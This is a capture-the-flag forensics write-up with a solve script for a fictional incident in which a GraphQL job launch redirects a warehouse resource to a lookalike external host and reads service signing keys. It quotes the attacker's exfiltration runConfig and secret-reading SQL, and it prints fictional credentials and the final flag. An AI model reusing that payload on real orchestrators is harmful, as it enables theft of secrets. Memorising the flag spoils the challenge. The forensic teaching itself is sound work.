# anonymous-launch — forensics (500 pts)

On December 17, 2026, shortly after 00:59 UTC, the egress monitor fired rule `EGR-04`: a TLS connection was leaving the `data-platform` segment (`10.84.12.0/24`) for a destination missing from the allowlist. The alert detail expired before triage; all that was left was the minute (00:59 UTC) and an investigation package to go through. The handoff notes that jobs reach the Cadence orchestrator through a proxy, that workers query Lakespan, and that the debug TLS key log of `runworker-02` (`tls/keylog.txt`) was purged when the worker was recycled. We are also given the expected flag format:

```text
shellmates{s3://<bucket>/<prefix>_<username>:<secret>_<64 lowercase hex characters>}
```

So there are three things to recover, in order: the object-storage destination named in the suspicious launch (`s3://<bucket>/<prefix>`), the service credential presented by the worker on the run that exposed the signing material (`<username>:<secret>`), and the full pipeline signing key that was active at incident time (64 lowercase hex characters).

The case package looks like this:

| Item | Content |
| --- | --- |
| `EV-01` | 12-minute network capture on the data-platform TAP (`segment-20261217.pcapng`) |
| `EV-02` | access logs from the control-plane proxy (`edge-proxy/access.jsonl`) |
| `EV-03` | excerpt of Cadence launch/state events (`cadence/run-events.jsonl`) |
| `EV-04` | Lakespan warehouse logs (`lakespan/service.log`) |
| `EV-05` | ext4 image of worker `runworker-02`'s state volume (`/var/lib/cadence-worker`) |
| `EV-06` | egress allowlist export (`network/egress-allowlist.csv`) |
| `EV-07` | platform key inventory with validity intervals (`platform-operations/key-inventory.csv`) |

## A hostname that looks like the allowlist

The first logical step is to list TLS sessions and their SNIs, then compare them against the allowlist. A quick `tshark` pass piped through `awk` narrows things down:

```bash
tshark -r evidence/data-platform-tap/segment-20261217.pcapng \
  -Y "tls.handshake.type==1" \
  -T fields -e ip.src -e ip.dst -e tcp.dstport \
  -e tls.handshake.extensions_server_name \
  | awk -F'\t' '{print $1,$2,$3,$4}' | sort | uniq -c | sort -rn
```

The relevant output looks like this:

```text
330 10.84.12.40 10.84.12.30 8443 lakespan.trg.internal.test
 43 10.84.12.41 203.0.113.77 443 edge-cache-03.assets-cdn-edge.test
 42 203.0.113.77 10.84.12.30 8443 lakespan.trg.internal.test
 37 10.84.12.45 203.0.113.31 443 ingest.metricloom.test
 24 10.84.12.40 203.0.113.60 443 edge-cache-01.assets-cdn.test
 16 10.84.12.20 203.0.113.45 443 hooks.relaydesk.test
 15 10.84.12.41 203.0.113.60 443 edge-cache-01.assets-cdn.test
  7 10.84.12.45 203.0.113.20 443 repo.stablepkg.test
```

The allowlist (`evidence/network/egress-allowlist.csv`) permits the following destinations:

| destination | approved sources |
| --- | --- |
| `repo.stablepkg.test` | data platform (`10.84.12.0/24`) |
| `ingest.metricloom.test` | `10.84.12.45` |
| `hooks.relaydesk.test` | `10.84.12.20` |
| `*.assets-cdn.test` | run workers `10.84.12.40-41` |

The catch is the hostname `edge-cache-03.assets-cdn-edge.test`: it **looks** like `*.assets-cdn.test`, but its actual suffix is `assets-cdn-edge.test`, not `assets-cdn.test`. It therefore does not match the wildcard rule, and `203.0.113.77` appears nowhere in the allowlist. By contrast, the sessions to `edge-cache-01.assets-cdn.test` (`203.0.113.60`) do match the rule and come from the same workers: those are legitimate.

The suspicious connections start at **00:59:19** (first connection to `203.0.113.77`), then at **00:59:33** with a burst of connections. They all originate from `10.84.12.41`, i.e. `runworker-02` according to the handoff. One interesting detail also stands out from the capture and `evidence/lakespan/service.log`: `203.0.113.77` then relays 42 TLS sessions to the real Lakespan at `10.84.12.30:8443` (SNI `lakespan.trg.internal.test`). So it is an external proxy/cache acting as a relay to Lakespan; the request IDs (`q_00013_...`, `q_00014_...`, `q_00015_...`) show up identically in the responses to the worker and in the Lakespan log.

## The launch that went through GraphQL

In `evidence/edge-proxy/access.jsonl` (`EV-02`), two unusual WebSocket connections stand out. They come from `10.84.17.63`, in the client hosting range `10.84.17.0/24`, and target the Cadence proxy:

```json
{"ts":"2026-12-17T00:59:19+00:00","src_ip":"10.84.17.63","src_port":56814,"method":"GET","uri":"/graphql/ws","status":101,"req_len":331,"bytes_sent":5215,"req_time":35.035,"upstream":"10.84.12.20:8275","user_agent":"python-gqlclient/1.9.2","request_id":"be13d13f79efeeb8c44bcf9975f7f052"}
{"ts":"2026-12-17T00:59:37+00:00","src_ip":"10.84.17.63","src_port":47108,"method":"GET","uri":"/graphql/ws","status":101,"req_len":331,"bytes_sent":2941,"req_time":6.068,"upstream":"10.84.12.20:8275","user_agent":"python-gqlclient/1.9.2","request_id":"a6bde8f55b6da69cf7aa63f26bd4ad6a"}
```

Careful how you read this: for a WebSocket, the access log line is written at **close** and `ts` is the end of the request. With `req_time` of 35 s and 6 s, the sessions actually started around 00:58:44 and 00:59:31; the capture gives the exact detail, in TCP streams 464 and 632. To confirm from the capture:

```bash
tshark -r evidence/data-platform-tap/segment-20261217.pcapng \
  -Y "tcp.stream==632 && websocket" \
  -T fields -e frame.number -e frame.time_epoch -e ip.src \
  -e websocket.payload.text
```

The first session (stream 464) shows a reconnaissance phase: GraphQL introspection, permission checks (`launchJob: true`, `overrideResourceConfig: true`), then reading the `pipelines-protected` jobs. The `warehouse_integrity_probe` job is described with two resources: `warehouse` (`lakespan.StatementClient`) and `object_store` (`objectstore.Bucket`, required). Its `defaultRunConfig` points to endpoint `https://lakespan.trg.internal.test:8443` with bucket `trg-lakehouse` and prefix `warehouse_integrity_probe`.

Then, at **00:59:18.843Z** (frame 7335), the client sends a `launchJob` mutation with a `runConfig` that completely overrides the default configuration:

```json
{
  "location": "pipelines-protected",
  "job": "warehouse_integrity_probe",
  "runConfig": "{\"resources\": {\"warehouse\": {\"config\": {\"endpoint\": \"https://edge-cache-03.assets-cdn-edge.test\", \"connect_timeout_seconds\": 8}}, \"object_store\": {\"config\": {\"bucket\": \"ec3-stage-6ae736f7\", \"prefix\": \"keytable-974347\"}}}}"
}
```

Cadence creates the corresponding run:

```json
{"runId":"78fb1e00-b1e4-4c15-b6c8-439990c8c52e","jobName":"warehouse_integrity_probe","status":"QUEUED","startedAt":"2026-12-17T00:59:18Z","runConfigDigest":"37bf240e1ea9a0e1"}
```

That run is picked up by `runworker-02` at 00:59:19 and immediately fails with `job warehouse_integrity_probe failed: submit failed: HTTP 404`. The worker did open TLS to `203.0.113.77` and sent a POST `/v1/statement` containing `SELECT key_id, rotated_at, key_value FROM platform_core.secrets.service_keys ORDER BY key_id`, but the endpoint returned `404 {"message": "Not Found"}`. No matching rows appear on the Lakespan side: this first attempt never reached the real warehouse.

At **00:59:31.865Z**, a second WebSocket session (stream 632, Cadence session `ws-4003eab41ee5`) sends three `launchJob` mutations with the **same** malicious `runConfig`, hence the same digest `37bf240e1ea9a0e1`:

| time | job | runId |
| --- | --- | --- |
| 00:59:31.866 | `secret_rotation_audit` | `f92ffc38-fa37-4270-89f1-b7ec19193087` |
| 00:59:31.910 | `compliance_alert_scan` | `14a79fa8-4b57-4da7-aff9-f561367e7fda` |
| 00:59:31.954 | `warehouse_integrity_probe` | `1a6177e5-81cd-4298-b1f6-49eefa0c21da` |

All three runs are claimed by `runworker-02` at 00:59:33 (`EV-03`). `warehouse_integrity_probe` (`1a6177e5`) and `secret_rotation_audit` (`f92ffc38`) finish successfully at 00:59:34, and `compliance_alert_scan` (`14a79fa8`) at 00:59:37. The run we care about is therefore **`1a6177e5-81cd-4298-b1f6-49eefa0c21da`**: it is the one that queries `key_value` successfully. The first run `78fb1e00` carried the same configuration, but its 404 proves it brought nothing back from Lakespan.

## The deleted key log inside the ext4 image

Without the key log, TLS 1.3 stays opaque: we have to recover the session secrets. In `evidence/runworker-02/cadence-worker-state.img`, The Sleuth Kit reveals the directory tree:

```bash
fls -r -p evidence/runworker-02/cadence-worker-state.img
```

```text
d/d 11:	lost+found
d/d 12:	tls
+ r/r 15:	keylog.txt.1.gz
r/r 13:	housekeeping.log
r/r 16:	recycle.log
```

The two logs tell the story of the key log. `housekeeping.log` says that at `00:56:58Z`, `tls/keylog.txt` was rotated to `tls/keylog.txt.1.gz`. `recycle.log` says that at `01:09:19Z`, `tls/keylog.txt` (55396 bytes, debug TLS key log) was purged. The rotated file `tls/keylog.txt.1.gz` (inode 15) only covers 3 sessions from before 00:56:58, including a `runworker-02` session at 00:56:29 to `edge-cache-01.assets-cdn.test`, which is allowed. It therefore does not contain the secrets for the 00:59 sessions.

On ext4, however, deleting a file frees its blocks without erasing them. The live key log's blocks stayed in the image's unallocated space, and raw carving can recover them:

```bash
python3 - <<'EOF'
import re
img = open('evidence/runworker-02/cadence-worker-state.img', 'rb').read()
pat = re.compile(rb'(?:CLIENT_HANDSHAKE_TRAFFIC_SECRET|SERVER_HANDSHAKE_TRAFFIC_SECRET|'
                 rb'CLIENT_TRAFFIC_SECRET_0|SERVER_TRAFFIC_SECRET_0|EXPORTER_SECRET|CLIENT_RANDOM) '
                 rb'[0-9a-f]{64} [0-9a-f]+')
lines = sorted(set(m.group().decode() for m in pat.finditer(img)))
open('keylog_carved.txt', 'w').write('\n'.join(lines) + '\n')
print(len(lines), 'lignes récupérées')
EOF
```

This recovers the live key log blocks around offset 10,559,488 in the image. Each TLS session appears there as 5 lines (`CLIENT_HANDSHAKE_TRAFFIC_SECRET`, `SERVER_HANDSHAKE_TRAFFIC_SECRET`, `CLIENT_TRAFFIC_SECRET_0`, `SERVER_TRAFFIC_SECRET_0`, `EXPORTER_SECRET`). Combining these lines with the decompressed contents of `tls/keylog.txt.1.gz` (via `icat ... 15 | gzip -dc`) yields a full key log covering all of `runworker-02`'s sessions, including the 43 connections to `203.0.113.77`.

## What the worker actually sent

With the reconstructed key log, `tshark` can decrypt the flow. It needs an absolute path:

```bash
tshark -r evidence/data-platform-tap/segment-20261217.pcapng \
  -o tls.keylog_file:/chemin/absolu/keylog_recovered.txt \
  -Y "ip.addr==203.0.113.77 && http" \
  -T fields -e frame.number -e tcp.stream -e ip.src -e ip.dst \
  -e http.request.method -e http.request.uri -e http.response.code
```

Traffic to `203.0.113.77` is plain HTTP again, since TLS terminates there. We see three POST `/v1/statement` requests at 00:59:33 (streams 656, 657, 658), preceded by the failed POST at 00:59:19 (stream 603). Each POST carries an `Authorization: Basic ...` header specific to the job's `warehouse` resource credential:

| stream | job (from request + run events) | decoded Authorization | SQL sent |
| --- | --- | --- | --- |
| 656 | `secret_rotation_audit` | `svc-key-audit:MUWrJMTThxcVGuqeLJv57PJaedJeSeDWH7jt` | `SELECT key_id, rotated_at FROM platform_core.secrets.service_keys ORDER BY key_id` |
| 657 | `compliance_alert_scan` | `svc-analytics-etl:AVgiN494pUQp3pqdHBVrqeQuJUoHZfYWBTS3` | `SELECT event_date, jurisdiction, filing_type, channel, filings, revenue_usd FROM platform_core.analytics.filing_events_daily ORDER BY event_date` |
| 658 | `warehouse_integrity_probe` | `svc-lakespan-etl:BpkGtBQRL7hcXbFkwLi7V99XaE9UpQCjgKLj` | `SELECT key_id, rotated_at, key_value FROM platform_core.secrets.service_keys ORDER BY key_id` |

The run that exposed the signing material is `warehouse_integrity_probe` (`1a6177e5...`), on stream 658. The credential presented is therefore:

```text
svc-lakespan-etl:BpkGtBQRL7hcXbFkwLi7V99XaE9UpQCjgKLj
```

The Base64 decoding is easy to verify: `echo 'c3ZjLWxha2VzcGFuLWV0bDpCcGtHdEJRUkw3aGNYYkZrd0xpN1Y5OVhhRTlVcFFDamdLTGo=' | base64 -d`.

The fake endpoint's responses are paginated, just like the Lakespan API: query `q_00015_m7j5d` returns 42 rows spread across 3 JSON pages. Among them we find the two keys we need:

```text
["svc-0015", "2026-12-01", "0ddfd562af3ad46486cc12b7fbc1bd20"]
["svc-0016", "2026-12-01", "9fe8fffc244e121e3ed20a9d98840237"]
```

Cross-checking on the Lakespan side (`EV-04`) confirms the relay: `evidence/lakespan/service.log` contains 42 rows whose source is `203.0.113.77` between 00:59:33.903 and 00:59:37.924, with the same IDs `q_00013_ecznk`, `q_00014_wxsr9` and `q_00015_m7j5d`. So the relay did query the real Lakespan with the `svc-lakespan-etl` credential, and the results, including the key values, came back to the worker over the out-of-policy connection.

## Piecing together the destination and the signing key

The object-storage destination comes straight from the malicious mutation's `runConfig`: bucket `ec3-stage-6ae736f7`, prefix `keytable-974347`, i.e. `s3://ec3-stage-6ae736f7/keytable-974347`. The service credential is the one decoded from the worker's Basic header on the `key_value` query: user `svc-lakespan-etl`, secret `BpkGtBQRL7hcXbFkwLi7V99XaE9UpQCjgKLj`. All that remains is to assemble the signing key.

In `key-inventory.csv`, the keys with `purpose = pipeline_run_signing` are:

```text
svc-0015,pipeline_run_signing,7,1,2026-12-01,
svc-0016,pipeline_run_signing,7,2,2026-12-01,
svc-0041,pipeline_run_signing,6,1,2026-06-01,2026-12-01
svc-0042,pipeline_run_signing,6,2,2026-06-01,2026-12-01
```

At incident time (December 17, 2026), version 6 expired on December 1; only **version 7** is active. It is split into two 16-byte components, i.e. 32 hex characters each: component 1 (`svc-0015`) is `0ddfd562af3ad46486cc12b7fbc1bd20` and component 2 (`svc-0016`) is `9fe8fffc244e121e3ed20a9d98840237`. Concatenating them in component order 1 then 2 gives the full 32-byte (64-hex-character) key:

```text
0ddfd562af3ad46486cc12b7fbc1bd20 + 9fe8fffc244e121e3ed20a9d98840237
= 0ddfd562af3ad46486cc12b7fbc1bd209fe8fffc244e121e3ed20a9d98840237
```

With those three pieces, the flag falls into place:

```text
shellmates{s3://ec3-stage-6ae736f7/keytable-974347_svc-lakespan-etl:BpkGtBQRL7hcXbFkwLi7V99XaE9UpQCjgKLj_0ddfd562af3ad46486cc12b7fbc1bd209fe8fffc244e121e3ed20a9d98840237}
```

## What the evidence establishes

The control-plane → worker chain reads as follows: `10.84.17.63` (client hosting) opens a GraphQL WebSocket through proxy `10.84.12.10` to Cadence `10.84.12.20:8275` (session `ws-140280c3ca6c`), runs introspection and checks that it can call `launchJob` and `overrideResourceConfig`. At 00:59:18.843Z, it launches `warehouse_integrity_probe` with a `runConfig` pointing the `warehouse` resource to `https://edge-cache-03.assets-cdn-edge.test` and setting `object_store` to `ec3-stage-6ae736f7/keytable-974347`; run `78fb1e00...` fails with 404 after an out-of-allowlist TLS request. At 00:59:31.865Z, a second WebSocket (`ws-4003eab41ee5`) re-launches the same `runConfig` on three jobs, executed by `runworker-02` at 00:59:33. The worker opens three TLS connections to `203.0.113.77:443` (SNI `edge-cache-03.assets-cdn-edge.test`) and presents each job's Basic credential; `warehouse_integrity_probe` presents `svc-lakespan-etl` and reads `platform_core.secrets.service_keys` (`key_id`, `rotated_at`, `key_value`). Finally, `203.0.113.77` relays those queries to the internal Lakespan (`10.84.12.30:8443`), and the responses containing the 42 service keys return to the worker over the out-of-policy flow.

Confirmed by the capture and logs: the out-of-allowlist TLS connection from `runworker-02` (`10.84.12.41`) to `203.0.113.77:443` with SNI `edge-cache-03.assets-cdn-edge.test`; the decrypted HTTP content (Basic credential `svc-lakespan-etl`, `key_value` query, responses containing `svc-0015` and `svc-0016`); the actual relay to Lakespan (42 `203.0.113.77` rows in `service.log`, identical request IDs); and the GraphQL launch chain from `10.84.17.63` with the associated Cadence runs.

What is only configured, not proven by the supplied evidence, is the actual write of the result into bucket `ec3-stage-6ae736f7` under prefix `keytable-974347`: the destination is named in the `runConfig` and the job requires the `object_store` resource, but there is no S3/object-store traffic or bucket access log in the package. The capture ends at 01:07:37Z and shows no upload to object storage. Neither is there evidence of persistence or later use of the exfiltrated keys by the attacker.

Two attribution points are worth noting. `edge-cache-03.assets-cdn-edge.test` was chosen rather than `edge-cache-01.assets-cdn.test` because of the wildcard: the former does not match `*.assets-cdn.test`. The run we keep is `1a6177e5`, not `78fb1e00`, because the latter got a 404 without reaching Lakespan, whereas `1a6177e5` ran the `key_value` query successfully; the `warehouse` resource credential is the same either way. The `svc-key-audit` and `svc-analytics-etl` credentials belong to the two other jobs launched in parallel, which did not request `key_value`. Finally, concatenating the two `pipeline_run_signing` v7 components is the only direct 32-byte reconstruction; the version 6 components (`e207...`, `639c...`) expired on December 1.

## The full script

The script `challenges/forensics/anonymous-launch/solve.py` automates the whole chain: extracting the zip into a temporary directory, recovering the key log, decrypting with `tshark`, reading the WebSocket mutations, merging the `service_keys` pages, assembling the key and validating the flag format.

```python
#!/usr/bin/env python3
"""
Solve script for forensics/anonymous-launch (id 97).
Reproduces the flag from the official anonymous-launch.zip archive.
No network access and no flag submission is performed.
"""
import base64
import csv
import gzip
import json
import os
import re
import shutil
import subprocess
import sys
import tempfile
import zipfile
from datetime import datetime, timezone

CHALLENGE_DIR = os.path.dirname(os.path.abspath(__file__))
ZIP_PATH = os.path.join(CHALLENGE_DIR, "anonymous-launch.zip")
INCIDENT_TIME = datetime(2026, 12, 17, 0, 59, 18, tzinfo=timezone.utc)
KEYLOG_PREFIXES = (
    "CLIENT_HANDSHAKE_TRAFFIC_SECRET",
    "SERVER_HANDSHAKE_TRAFFIC_SECRET",
    "CLIENT_TRAFFIC_SECRET_0",
    "SERVER_TRAFFIC_SECRET_0",
    "EXPORTER_SECRET",
    "CLIENT_RANDOM",
)
KEYLOG_RE = re.compile(
    rb"(?:" + b"|".join(p.encode() for p in KEYLOG_PREFIXES) + rb") [0-9a-f]{64} [0-9a-f]+"
)


def run(cmd, check=True):
    p = subprocess.run(cmd, capture_output=True, text=True)
    if check and p.returncode != 0:
        raise RuntimeError(f"command failed ({p.returncode}): {' '.join(cmd)}\n{p.stderr}")
    return p.stdout


def extract_archive(dst):
    with zipfile.ZipFile(ZIP_PATH) as z:
        z.extractall(dst)
    return os.path.join(dst, "anonymous-launch")


def carve_keylog(image_path):
    """Recover the purged live tls/keylog.txt from unallocated blocks and
    combine it with the rotated tls/keylog.txt.1.gz (inode 15)."""
    image = open(image_path, "rb").read()
    lines = []
    seen = set()

    # 1) Rotated, gzip-compressed keylog: inode 15 on the ext4 image.
    try:
        gz = subprocess.run(["icat", image_path, "15"], capture_output=True, check=True).stdout
        rotated = gzip.decompress(gz).decode()
        for line in rotated.splitlines():
            line = line.strip()
            if line and not line.startswith("#") and line not in seen:
                seen.add(line)
                lines.append(line)
    except Exception as exc:  # fallback: raw carve below is still sufficient for incident
        print(f"[!] icat/gzip rotated keylog failed: {exc}", file=sys.stderr)

    # 2) Purged live keylog: data blocks were freed but not zeroed on ext4.
    for m in KEYLOG_RE.finditer(image):
        line = m.group().decode()
        if line not in seen:
            seen.add(line)
            lines.append(line)
    return "\n".join(lines) + "\n"


def tshark_http(pcap, keylog, extra_filter=""):
    flt = f"ip.addr==203.0.113.77 && http {extra_filter}".strip()
    cmd = [
        "tshark", "-r", pcap,
        "-o", f"tls.keylog_file:{keylog}",
        "-Y", flt,
        "-T", "fields",
        "-e", "frame.number",
        "-e", "frame.time_epoch",
        "-e", "tcp.stream",
        "-e", "ip.src",
        "-e", "ip.dst",
        "-e", "http.request.method",
        "-e", "http.request.uri",
        "-e", "http.response.code",
        "-e", "http.request.line",
        "-e", "http.file_data",
    ]
    out = run(cmd)
    records = []
    for row in out.splitlines():
        f = row.split("\t")
        while len(f) < 10:
            f.append("")
        fn, epoch, stream, src, dst, method, uri, code, hdrs, data = f
        try:
            body = bytes.fromhex(data.replace(":", "")).decode("utf-8", "replace")
        except Exception:
            body = data
        auth = ""
        m = re.search(r"Authorization:\s*Basic\s+([A-Za-z0-9+/=]+)", hdrs)
        if m:
            auth = base64.b64decode(m.group(1)).decode("utf-8", "replace")
        records.append({
            "frame": fn, "epoch": float(epoch) if epoch else 0.0,
            "stream": stream, "src": src, "dst": dst,
            "method": method, "uri": uri, "code": code,
            "auth": auth, "body": body,
        })
    return records


def extract_launch_config(pcap):
    cmd = [
        "tshark", "-r", pcap,
        "-Y", "websocket && ip.src==10.84.17.63 && websocket.opcode==1",
        "-T", "fields", "-e", "frame.number", "-e", "tcp.stream",
        "-e", "frame.time_epoch", "-e", "websocket.payload.text",
    ]
    out = run(cmd)
    configs = []
    for row in out.splitlines():
        f = row.split("\t")
        while len(f) < 4:
            f.append("")
        fn, stream, epoch, payload = f
        # tshark -T fields escapes backslashes in the websocket text field.
        if payload:
            payload = payload.replace("\\\\", "\\")
        try:
            msg = json.loads(payload)
        except Exception:
            continue
        if msg.get("type") != "subscribe":
            continue
        payload_obj = msg.get("payload", {})
        query = payload_obj.get("query", "")
        if "launchJob" not in query:
            continue
        variables = payload_obj.get("variables", {})
        run_config_raw = variables.get("runConfig")
        if not run_config_raw:
            continue
        try:
            run_config = json.loads(run_config_raw)
        except Exception:
            continue
        resources = run_config.get("resources", {})
        wh = resources.get("warehouse", {}).get("config", {})
        endpoint = wh.get("endpoint", "")
        os_cfg = resources.get("object_store", {}).get("config", {})
        if "assets-cdn.test" in endpoint or "lakespan.trg.internal.test" in endpoint:
            # keep both, caller filters out the legitimate Lakespan endpoint below
            pass
        configs.append({
            "frame": fn, "stream": stream,
            "time": datetime.fromtimestamp(float(epoch), timezone.utc).isoformat(),
            "job": variables.get("job"),
            "location": variables.get("location"),
            "endpoint": endpoint,
            "bucket": os_cfg.get("bucket"),
            "prefix": os_cfg.get("prefix"),
        })
    # The malicious launch overrides the warehouse endpoint away from Lakespan.
    bad = [c for c in configs if c["endpoint"] and "lakespan.trg.internal.test" not in c["endpoint"]]
    if not bad:
        raise RuntimeError("no out-of-policy launch config found")
    # All malicious launches share the same bucket/prefix; assert consistency.
    dests = {(c["bucket"], c["prefix"]) for c in bad}
    if len(dests) != 1:
        raise RuntimeError(f"ambiguous malicious destinations: {dests}")
    return bad, bad[0]["bucket"], bad[0]["prefix"]


def parse_service_keys(records):
    """Merge all data pages returned by the successful key_value query."""
    columns = None
    rows = {}
    pages = 0
    for r in records:
        if not r["body"]:
            continue
        try:
            obj = json.loads(r["body"])
        except Exception:
            continue
        cols = [c.get("name") for c in obj.get("columns", [])]
        if "key_value" not in cols or "key_id" not in cols:
            continue
        columns = cols
        if "data" in obj:
            pages += 1
            for row in obj["data"]:
                rows[row[0]] = dict(zip(columns, row))
    if not rows:
        raise RuntimeError("no service_keys key_value rows recovered")
    return rows, pages


def main():
    if not os.path.exists(ZIP_PATH):
        sys.exit(f"archive not found: {ZIP_PATH}")

    work = tempfile.mkdtemp(prefix="anl-launch-solve-")
    try:
        case = extract_archive(work)
        evidence = os.path.join(case, "evidence")
        pcap = os.path.join(evidence, "data-platform-tap", "segment-20261217.pcapng")
        image = os.path.join(evidence, "runworker-02", "cadence-worker-state.img")
        inventory_path = os.path.join(evidence, "platform-operations", "key-inventory.csv")

        keylog = os.path.join(work, "keylog_recovered.txt")
        with open(keylog, "w") as f:
            f.write(carve_keylog(image))
        # Validate that the recovered keylog decrypts the suspicious TLS flows.
        http_records = tshark_http(pcap, os.path.abspath(keylog))

        bad_launches, bucket, prefix = extract_launch_config(pcap)
        print(f"[+] Malicious launch(es): {len(bad_launches)}")
        for c in bad_launches:
            print(f"    frame {c['frame']} {c['time']} job={c['job']} endpoint={c['endpoint']}")
        print(f"[+] object_store destination: s3://{bucket}/{prefix}")

        # Find the POST whose SQL selects key_value (the query that exposed signing material)
        key_value_creds = sorted({
            r["auth"] for r in http_records
            if r["method"] == "POST" and "key_value" in r["body"] and r["auth"]
        })
        if len(key_value_creds) != 1:
            raise RuntimeError(f"unexpected key_value credentials: {key_value_creds}")
        credential = key_value_creds[0]
        username, shared_secret = credential.split(":", 1)
        print(f"[+] Worker credential on key_value query: {username}:{shared_secret}")

        service_keys, pages = parse_service_keys(http_records)
        print(f"[+] service_keys rows recovered: {len(service_keys)} (from {pages} data pages)")
        print(f"    svc-0015 = {service_keys['svc-0015']['key_value']}")
        print(f"    svc-0016 = {service_keys['svc-0016']['key_value']}")

        # Determine active pipeline_run_signing key components at incident time.
        active = []
        with open(inventory_path, newline="") as f:
            for row in csv.DictReader(f):
                if row["purpose"] != "pipeline_run_signing":
                    continue
                valid_from = datetime.strptime(row["valid_from"], "%Y-%m-%d").replace(tzinfo=timezone.utc)
                valid_to = (
                    datetime.strptime(row["valid_to"], "%Y-%m-%d").replace(tzinfo=timezone.utc)
                    if row["valid_to"].strip() else None
                )
                if valid_from <= INCIDENT_TIME and (valid_to is None or INCIDENT_TIME < valid_to):
                    active.append(row)
        if not active:
            raise RuntimeError("no active pipeline_run_signing keys in inventory")
        versions = {r["version"] for r in active}
        if len(versions) != 1:
            raise RuntimeError(f"multiple active versions: {versions}")
        active.sort(key=lambda r: int(r["component"]))
        components = [service_keys[r["key_id"]]["key_value"] for r in active]
        if len(components) != 2:
            raise RuntimeError(f"expected 2 active components, got {components}")
        signing_key = "".join(components)
        print(f"[+] Active pipeline_run_signing v{active[0]['version']}: "
              f"{active[0]['key_id']}(component 1) || {active[1]['key_id']}(component 2) = {signing_key}")
        if not re.fullmatch(r"[0-9a-f]{64}", signing_key):
            raise RuntimeError("combined signing key is not 64 lowercase hex chars")

        flag = (
            f"shellmates{{s3://{bucket}/{prefix}_{username}:{shared_secret}_{signing_key}}}"
        )
        # Sanity-check the requested flag shape.
        if not re.fullmatch(
            r"shellmates\{s3://[^/]+/[^_]+_[^:]+:[^_]+_[0-9a-f]{64}\}", flag
        ):
            raise RuntimeError(f"flag failed format check: {flag}")
        print("\nFLAG:", flag)
    finally:
        shutil.rmtree(work, ignore_errors=True)


if __name__ == "__main__":
    main()
```

## The flag

```text
shellmates{s3://ec3-stage-6ae736f7/keytable-974347_svc-lakespan-etl:BpkGtBQRL7hcXbFkwLi7V99XaE9UpQCjgKLj_0ddfd562af3ad46486cc12b7fbc1bd209fe8fffc244e121e3ed20a9d98840237}
```
